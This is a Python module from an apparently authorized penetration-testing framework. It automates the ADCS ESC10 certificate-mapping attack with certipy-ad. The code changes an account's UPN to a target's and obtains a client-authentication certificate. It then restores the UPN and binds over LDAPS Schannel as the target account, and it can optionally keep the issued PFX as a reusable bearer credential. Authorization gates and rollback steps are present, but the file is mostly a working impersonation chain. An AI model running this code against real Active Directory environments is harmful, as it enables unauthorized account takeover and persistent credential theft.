"""ESC10 Schannel UPN-mapping path using the scoped identity's own certificate.

The active identity must be the enrollable account whose UPN can be changed.
The executor records its original UPN (including confirmed absence), temporarily
sets the target UPN, requests a client-authentication certificate, restores and
verifies the original UPN state,
then checks whether LDAPS Schannel maps the certificate to the target account.
The separate-account subclass binds a writer A and an enrolling account B.
The server's mapping registry value is not assumed: a successful mapped
Schannel bind is the terminal proof, including a selected computer account.
"""
from __future__ import annotations

import re
from contextlib import contextmanager
from pathlib import Path

from .. import proof, states
from ..credential_store import CredentialStore
from ..recommend import values
from ._rollback_common import key_material_obligation, key_material_paths
from .adcs_esc1 import ADCSESC1Executor, _RE_REQ_ISSUED
from .base import CAP_PFX, Credential, StepRecord, redact_argv


_UPN = re.compile(r"^\s*userPrincipalName\s*:\s*(\S+)\s*$", re.I | re.M)
_ACCOUNT_READ = re.compile(r"Reading attributes for\b", re.I)
_UPDATED = re.compile(r"Successfully updated\b", re.I)
_CERT_UPN = re.compile(r"Got certificate with UPN\s*['\"]?([^'\"\s]+)", re.I)
_SAN_UPN = re.compile(r"SAN UPN:\s*['\"]?([^'\"\s]+)", re.I)
_SCHANNEL_ID = re.compile(r"Authenticated to [^\n]+ as:\s*['\"]?u:([^'\"\s]+)", re.I)


class ADCSESC10Executor(ADCSESC1Executor):
    technique = "ADCS-ESC10"
    mapping_method = "schannel"
    retention_supported = True
    verified_recipe = True  # proved with an authorized lab fixture; the default test principal lacks self-UPN write
    recovers_credentials = False
    recipe_ref = ("Lab-fixture-verified ADCS-ESC10 self-account UPN path: read original UPN or absence; "
                  "set target UPN; request User certificate; restore original UPN state "
                  "with independent read-back; certipy auth -ldap-shell must bind "
                  "as the target; destroy issued PFX by default or retain the proved bearer")

    def _retained_pfx(self, ctx, principal, pfx):
        if not pfx:
            raise ValueError("missing bearer material")
        material = Path(pfx)
        if not material.is_file() or not material.stat().st_size:
            raise ValueError("missing bearer material")
        material.chmod(0o600)
        account = self._upn(principal, ctx.config.domain)
        credential = Credential(
            state=states.cred_for(account), channel=CAP_PFX,
            value=str(material), principal=account, domain=ctx.config.domain,
            secret_type="pfx", source_technique=self.technique,
            auth_usable=False,
        )
        CredentialStore.from_config(ctx.config).upsert([credential])
        return [credential]

    def param_specs(self, ctx, finding):
        specs = super().param_specs(ctx, finding)
        for spec in specs:
            if spec.name == "template":
                spec.recommended = (finding.entity or {}).get("template") or "User"
                spec.description = "Enrollable client-authentication template for the scoped identity."
        return [s for s in specs if s.name not in ("target_host", "ldap_scheme")]

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            "certipy-ad account read -user <scoped-account> (record original UPN or confirmed absence)",
            f"certipy-ad account update -user <scoped-account> -upn {self._upn(v['impersonate'], ctx.config.domain)}",
            f"certipy-ad req -ca {v['ca']} -template {v['template']} -target {v['ca_host']}",
            "certipy-ad account update -upn <original-or-empty> + independent account read-back",
            "certipy-ad auth -pfx *** -ldap-shell (Schannel must map to target)",
            ("RETAIN: store the proved PFX; verify original UPN remains restored"
             if ctx.config.retain_access else
             "ROLLBACK: destroy issued PFX and verify original UPN remains restored"),
        ]

    @staticmethod
    def _upn(principal, domain):
        if "\\" in principal:
            principal = principal.rsplit("\\", 1)[1]
        return principal if "@" in principal else f"{principal}@{domain}"

    @staticmethod
    def _sam(username):
        return (username or "").rsplit("\\", 1)[-1].split("@", 1)[0]

    def _victim_auth(self, cfg):
        # Certipy splits user@domain into SAM + domain for NTLM authentication.
        # Use the stable SAM name even while its UPN attribute is changed.
        auth = self._op_auth_argv(cfg)
        auth[1] = f"{self._sam(cfg.username)}@{cfg.domain}"
        return auth

    @contextmanager
    def _identity_binding(self, ctx, v):
        auth = self._victim_auth(ctx.config)
        yield self._sam(ctx.config.username), auth, auth, None

    def _account_read(self, ctx, sam, steps=None, auth=None):
        cfg = ctx.config
        argv = ["certipy-ad", "account", "read", *(auth or self._victim_auth(cfg)),
                "-dc-ip", cfg.dc_ip, "-user", sam]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s)
        output = (res.stdout or "") + (res.stderr or "")
        read_ok = res.returncode == 0 and bool(_ACCOUNT_READ.search(output))
        match = _UPN.search(output) if read_ok else None
        if steps is not None:
            steps.append(StepRecord("account_read", read_ok, redact_argv(argv), res.returncode,
                                    note="UPN present" if match else "UPN absent" if read_ok
                                         else "account read unconfirmed"))
        return read_ok, (match.group(1) if match else None)

    def _account_update(self, ctx, sam, upn, steps=None, auth=None):
        cfg = ctx.config
        argv = ["certipy-ad", "account", "update", *(auth or self._victim_auth(cfg)),
                "-dc-ip", cfg.dc_ip, "-user", sam, "-upn", upn or ""]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s)
        ok = res.returncode == 0 and bool(_UPDATED.search(
            (res.stdout or "") + (res.stderr or "")))
        if steps is not None:
            steps.append(StepRecord("account_update", ok, redact_argv(argv), res.returncode))
        return ok

    def _restore_upn(self, ctx, obligation, steps=None):
        if ctx.authorizer.authorize("rollback", {"account": obligation["account"]}) == "denied":
            return False
        updated = self._account_update(ctx, obligation["account"],
                                       obligation["original_upn"], steps,
                                       obligation.get("writer_auth"))
        read_ok, observed = self._account_read(ctx, obligation["account"], steps,
                                               obligation.get("writer_auth"))
        original = obligation["original_upn"]
        return updated and read_ok and (observed is not None
                                       and observed.casefold() == original.casefold()
                                       if original is not None else observed is None)

    def execute(self, ctx, finding, params):
        v = values(params)
        with self._identity_binding(ctx, v) as binding:
            return self._execute_bound(ctx, finding, params, binding)

    def _issued_certificate_matches(self, output, target_upn):
        """Recipe-specific certificate condition beyond issuance and UPN."""
        return True

    def _prove_certificate(self, ctx, v, pfx, target_upn, out_dir, steps, errors, artifact):
        """Return (proved, cache path, terminal predicate clause)."""
        cfg = ctx.config
        argv = ["certipy-ad", "auth", "-pfx", pfx, "-dc-ip", cfg.dc_ip,
                "-ldap-shell", "-ldap-scheme", "ldaps"]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir),
                             input_data="exit\n")
        output = (res.stdout or "") + (res.stderr or "")
        san = _SAN_UPN.search(output)
        mapped = _SCHANNEL_ID.search(output)
        target_sam = self._sam(v["impersonate"])
        # Certipy can render one or several literal backslashes between the
        # NetBIOS domain and SAM name. Treat only that separator run as syntax.
        mapped_parts = re.split(r"\\+", mapped.group(1)) if mapped else []
        mapped_domain, mapped_sam = (mapped_parts if len(mapped_parts) == 2
                                     else ("", ""))
        auth_ok = (res.returncode == 0 and san is not None and mapped is not None
                   and san.group(1).casefold() == target_upn.casefold()
                   and mapped_domain.casefold() in
                   {cfg.domain.casefold(), cfg.netbios.casefold()}
                   and mapped_sam.casefold() == target_sam.casefold())
        steps.append(StepRecord("schannel_auth", auth_ok, redact_argv(argv), res.returncode))
        if not auth_ok:
            errors.append("schannel_mapping_not_proved")
        return auth_ok, None, f"mapped over LDAPS Schannel to {target_sam}@{cfg.domain}"

    def _retain_proved_material(self, ctx, principal, pfx, ccache):
        return self._retained_pfx(ctx, principal, pfx)

    def _execute_bound(self, ctx, finding, params, binding):
        cfg, v = ctx.config, values(params)
        artifact = {}
        sam, writer_auth, enroller_auth, enroller_env = binding
        target_upn = self._upn(v["impersonate"], cfg.domain)
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)
        steps, errors = [], []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def finish(terminal=None, complete=False):
            artifact.update(self._artifact(steps, gate, mutation, terminal, complete, errors))
            return artifact

        if cfg.retain_access and ctx.composed:
            errors.append("retention_unsupported_in_composed_chain")
            return finish()

        read_ok, original = self._account_read(ctx, sam, steps, writer_auth)
        if not read_ok or (original is not None and original.casefold() == target_upn.casefold()):
            errors.append("original_upn_unconfirmed_or_already_target")
            return finish()
        verdict = ctx.authorizer.authorize(
            "adcs_account_upn_write", {"account": sam, "target_upn": target_upn})
        if verdict == "denied":
            gate.update(classifier="denied", op="adcs_account_upn_write")
            errors.append("gate_denied:adcs_account_upn_write")
            return finish()
        if verdict == "approved":
            gate.update(classifier="approved", op="adcs_account_upn_write")

        ctx._pending_teardown = {
            **key_material_obligation(out_dir, ca=v["ca"], serial=None),
            "account": sam, "original_upn": original, "request_started": False,
            "writer_auth": writer_auth,
        }
        if not self._account_update(ctx, sam, target_upn, steps, writer_auth):
            errors.append("upn_update_failed")
            # A failed write can still have applied. Read back before deciding
            # whether teardown is required; an unchanged original is clean.
            read_ok, observed = self._account_read(ctx, sam, steps, writer_auth)
            unchanged = read_ok and (observed.casefold() == original.casefold()
                                     if original is not None and observed is not None
                                     else original is None and observed is None)
            if unchanged:
                ctx._pending_teardown = None
            else:
                mutation["applied"] = True
            return finish()
        mutation["applied"] = True
        read_ok, observed = self._account_read(ctx, sam, steps, writer_auth)
        if not read_ok or observed is None or observed.casefold() != target_upn.casefold():
            errors.append("upn_write_not_confirmed")
            return finish()

        verdict = ctx.authorizer.authorize(
            "adcs_cert_request", {"ca": v["ca"], "template": v["template"],
                                  "upn": target_upn})
        if verdict == "denied":
            gate.update(classifier="denied", op="adcs_cert_request")
            errors.append("gate_denied:adcs_cert_request")
            return finish()
        if verdict == "approved":
            gate.update(classifier="approved", op="adcs_cert_request")

        argv = ["certipy-ad", "req", *enroller_auth, "-dc-ip", cfg.dc_ip,
                "-target", v["ca_host"], "-ca", v["ca"], "-template", v["template"]]
        ctx._pending_teardown["request_started"] = True
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir),
                             env=enroller_env)
        output = (res.stdout or "") + (res.stderr or "")
        cert_upn = _CERT_UPN.search(output)
        issued = (res.returncode == 0 and bool(_RE_REQ_ISSUED.search(output))
                  and cert_upn is not None
                  and cert_upn.group(1).casefold() == target_upn.casefold()
                  and self._issued_certificate_matches(output, target_upn))
        pfx = self._parse_pfx(output, out_dir, v["impersonate"])
        serial = self._parse_serial(output)
        ctx._pending_teardown.update(pfx=pfx, serial=serial)
        steps.append(StepRecord("cert_request", issued, redact_argv(argv), res.returncode))
        if not issued:
            errors.append("cert_request_failed_or_wrong_upn")
            return finish()

        restored = self._restore_upn(ctx, ctx._pending_teardown, steps)
        if not restored:
            errors.append("upn_restore_unverified")
            return finish()

        auth_ok, ccache, proof_clause = self._prove_certificate(
            ctx, v, pfx, target_upn, out_dir, steps, errors, artifact)
        if ccache:
            ctx._pending_teardown["ccache"] = ccache
        target_sam = self._sam(v["impersonate"])

        retained = False
        if cfg.retain_access and auth_ok:
            try:
                artifact["_retained_credentials"] = self._retain_proved_material(
                    ctx, v["impersonate"], pfx, ccache)
            except (OSError, ValueError, TypeError):
                errors.append("retention_persistence_failed")
            else:
                mutation["retained"] = True
                retained = True
        paths = key_material_paths(ctx._pending_teardown)
        key_ok = True if retained else self._destroy_key_material(paths, steps)
        mutation["rollback"].update(
            performed=True, verified=bool(restored and key_ok),
            method=("restore original UPN with read-back; retain proved key material"
                    if retained else
                    "restore original UPN with read-back + destroy issued key material"))
        if not mutation["rollback"]["verified"]:
            errors.append("rollback_unverified")
        if serial and not retained:
            errors.append(f"advisory:ca_db_revocation_followup:serial={serial}")
        terminal = proof.build_terminal_fact(
            self.terminal_kind, ok=auth_ok, impersonated=v["impersonate"],
            predicate=(f"after restoring the original UPN of {sam}, a certificate "
                       f"issued by {v['ca']} {proof_clause}"),
            proof_token=proof.proof_token(self.technique, cfg.domain, v["ca"],
                                          v["template"], target_sam,
                                          self.mapping_method),
            extra={"ca": v["ca"], "template": v["template"], "ca_host": v["ca_host"]},
        )
        return finish(terminal, bool(auth_ok and mutation["rollback"]["verified"]
                                     and (retained or not cfg.retain_access)))

    def teardown(self, ctx, obligation):
        restored = self._restore_upn(ctx, obligation)
        keys = (self._destroy_key_material(key_material_paths(obligation), [])
                if obligation.get("request_started") else True)
        return {"performed": True, "verified": bool(restored and keys),
                "method": "restore original UPN with read-back + destroy issued key material"}
